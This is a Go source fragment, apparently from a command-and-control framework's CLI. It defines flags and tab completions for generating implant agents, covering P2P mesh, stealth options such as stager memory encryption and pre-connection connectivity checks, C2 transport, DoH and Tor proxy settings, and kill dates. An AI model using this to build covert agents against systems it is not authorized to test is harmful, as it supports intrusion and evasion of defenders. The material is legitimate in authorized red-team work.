	addFlagToGroup(genAgentCmd, "Mesh networking (P2P) Options", "p2p", "p2p-transport", "p2p-relay-port", "mesh-gossip-port", "direct-c2", "persistent-router", "peers")

	// Group 5: Stealth & Connectivity
	genAgentCmd.Flags().BoolP("stager", "", false, "Built for stager (enables memory encryption and suspension)")
	genAgentCmd.Flags().BoolP("NCSI", "", false, "Use NCSI to check for Internet connectivity before connecting to C2")
	genAgentCmd.Flags().IntP("operator-idle-timeout", "", 1800, "Operator idle timeout in seconds before C2 refuses agent connections (0 disables idle timeout)")
	addFlagToGroup(genAgentCmd, "Stealth & Connectivity Options", "stager", "NCSI", "operator-idle-timeout")

	// CC is required for a build; --list-agent-tags is handled before it.

	// Help Template for flag grouping
	groups := []string{
		"Payload & Target Options",
		"Agent Build Options",
		"C2 Transport Options",
		"Beaconing Options (HTTP Mode)",
		"Mesh networking (P2P) Options",
		"Stealth & Connectivity Options",
	}
	groupedFlagHelp(genAgentCmd, groups)

	// completers
	_ = genAgentCmd.RegisterFlagCompletionFunc("agent-tags", completeFlagValues(builder.AllAgentTags()...))
	carapace.Gen(genAgentCmd).FlagCompletion(carapace.ActionMap{
		"type":            carapace.ActionValues(builder.PayloadTypeList...),
		"arch":            carapace.ActionValues(builder.ArchListAll...),
		"agent-tags":      carapace.ActionValues(builder.AllAgentTags()...),
		"cc":              carapace.ActionValues(c2AddressCompletions()...),
		"cc-http-port":    carapace.ActionValues(c2PortCompletions()...),
		"cdn":             carapace.ActionValues("wss://", "ws://"),
		"doh":             carapace.ActionValues("https://1.1.1.1/dns-query", "https://8.8.8.8/dns-query", "https://9.9.9.9/dns-query"),
		"ech":             carapace.ActionValues(),
		"proxy":           carapace.ActionValues("socks5://127.0.0.1:9050", "socks5://"),
		"c2-channel-mode": carapace.ActionValues(transport.AllC2ChannelModes()...),
		"p2p-transport":   carapace.ActionValues(transport.AllTransportNames()...),
		"kill-date":       carapace.ActionValues("none"),
	})
	return genAgentCmd
}
